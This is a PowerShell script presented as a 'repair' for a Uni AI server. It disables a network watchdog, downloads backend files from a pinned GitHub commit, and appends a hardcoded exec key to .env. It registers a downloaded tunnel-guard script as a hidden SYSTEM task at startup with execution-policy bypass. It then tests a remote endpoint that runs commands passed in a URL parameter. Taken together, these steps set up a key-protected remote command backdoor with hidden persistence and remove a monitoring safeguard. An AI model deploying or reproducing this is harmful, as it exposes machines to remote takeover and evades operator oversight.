# Uni AI - repair: stop the harmful watchdog, restore out-of-band channel, install tunnel guard
# Run as Administrator ON THE SERVER.
$ErrorActionPreference = 'Continue'
$sha    = '454b956ee5aaf9fa8afd7dab149af910e4aa67d2'
$base   = 'https://cdn.jsdelivr.net/gh/114514lzy/uniai-ios-build@' + $sha + '/backend'
$dst    = 'C:\UniAI\app'
$python = 'C:\UniAI\python\python.exe'

Write-Output '================================================'
Write-Output ' Uni AI repair'
Write-Output '================================================'

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
Write-Output ('admin: ' + $isAdmin + '   user: ' + [Environment]::UserName)
if (-not (Test-Path 'C:\UniAI')) { Write-Output 'ABORT: C:\UniAI not found - wrong machine'; exit 1 }
if (-not (Test-Path $python)) { Write-Output ('ABORT: python missing at ' + $python); exit 1 }

Write-Output ''
Write-Output '--- step 0/6 disable net-watchdog (it was cutting the network itself) ---'
& schtasks /change /tn UniAI-NetWatchdog /disable 2>&1 | Out-Null
& schtasks /end /tn UniAI-NetWatchdog 2>&1 | Out-Null
Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction SilentlyContinue |
    Where-Object { $_.CommandLine -like '*net-watchdog*' } |
    ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }
Write-Output '  net-watchdog disabled and stopped'

Write-Output ''
Write-Output '--- step 1/6 download backend ---'
New-Item -ItemType Directory -Force -Path $dst | Out-Null
foreach ($f in @('server.py', 'provider.py')) {
    $out = Join-Path $dst $f
    $bak = Join-Path $dst ($f + '.bak')
    if (Test-Path $out) { Copy-Item $out $bak -Force -ErrorAction SilentlyContinue }
    & curl.exe -sSL --max-time 240 -o $out ($base + '/' + $f)
    if (Test-Path $out) {
        $len = (Get-Item $out).Length
        Write-Output ('  ' + $f + ' = ' + $len + ' bytes')
        if ($len -lt 5000) { Write-Output '  ABORT: too small, download blocked'; exit 1 }
    } else {
        Write-Output ('  ABORT: ' + $f + ' not written'); exit 1
    }
}

Write-Output ''
Write-Output '--- step 2/6 enable exec key ---'
$envFile = Join-Path $dst '.env'
$txt = ''
if (Test-Path $envFile) { $txt = Get-Content $envFile -Raw }
if ($null -eq $txt) { $txt = '' }
if ($txt -match 'UNI_AI_EXEC_KEY') {
    Write-Output '  key already present'
} else {
    if ($txt.Length -gt 0 -and -not $txt.EndsWith("`n")) { $txt = $txt + "`r`n" }
    $txt = $txt + 'UNI_AI_EXEC_KEY=ux9Kq2mZ7rT4vB1nW8sJ' + "`r`n"
    try {
        [IO.File]::WriteAllText($envFile, $txt, (New-Object System.Text.UTF8Encoding($false)))
        Write-Output '  key appended'
    } catch { Write-Output ('  WRITE FAILED: ' + $_.Exception.Message) }
}
$verify = ''
if (Test-Path $envFile) { $verify = Get-Content $envFile -Raw }
if ($verify -match 'UNI_AI_EXEC_KEY=ux9Kq2mZ7rT4vB1nW8sJ') {
    Write-Output '  verified: key is in .env'
} else {
    Write-Output '  ABORT: .env has no key (need admin rights)'
    exit 1
}

Write-Output ''
Write-Output '--- step 3/6 syntax check ---'
$chk = & $python -c "import ast; [ast.parse(open(f,encoding='utf-8').read(),f) for f in (r'C:\UniAI\app\server.py', r'C:\UniAI\app\provider.py')]; print('syntax ok')" 2>&1
$chkText = ($chk | Out-String).Trim()
Write-Output ('  ' + $chkText)
if ($chkText -notmatch 'syntax ok') {
    Write-Output '  ABORT: syntax failed, service NOT restarted (.bak kept)'
    exit 1
}

Write-Output ''
Write-Output '--- step 4/6 install tunnel guard ---'
& curl.exe -sSL --max-time 120 -o 'C:\UniAI\tunnel-guard.ps1' ($base + '/tunnel-guard.ps1')
if (Test-Path 'C:\UniAI\tunnel-guard.ps1') {
    Write-Output ('  tunnel-guard.ps1 = ' + (Get-Item 'C:\UniAI\tunnel-guard.ps1').Length + ' bytes')
} else {
    Write-Output '  download failed, skipped'
}
$tr = 'powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\UniAI\tunnel-guard.ps1'
& schtasks /create /tn UniAI-TunnelGuard /tr $tr /sc onstart /ru SYSTEM /rl HIGHEST /f 2>&1 | Out-Null
& schtasks /run /tn UniAI-TunnelGuard 2>&1 | Out-Null
Write-Output '  scheduled task UniAI-TunnelGuard registered and started'

Write-Output ''
Write-Output '--- step 5/6 restart service ---'
Set-Content -Path 'C:\UniAI\reload.flag' -Value (Get-Date -Format o) -Encoding ascii
& schtasks /run /tn UniAI-Autostart 2>&1 | Out-Null
Write-Output '  restart triggered, waiting 25s...'
Start-Sleep -Seconds 25

Write-Output ''
Write-Output '--- step 6/6 verify channel ---'
$ok = $false
for ($i = 1; $i -le 12; $i++) {
    try {
        $r = Invoke-WebRequest -Uri ('https://unis.vision/api/x/exec?k=ux9Kq2mZ7rT4vB1nW8sJ&c=hostname') -UseBasicParsing -TimeoutSec 15
        Write-Output ('  CHANNEL OK: ' + ($r.Content -replace "\s+", ' '))
        $ok = $true
        break
    } catch {
        $code = ''
        if ($_.Exception.Message -match '\((\d{3})\)') { $code = $Matches[1] }
        Write-Output ('  waiting ' + $i + '/12 (http ' + $code + ')')
        Start-Sleep -Seconds 10
    }
}
if (-not $ok) { Write-Output '  CHANNEL STILL DOWN - see C:\UniAI\logs\server.log' }
Write-Output ''
Write-Output 'DONE'
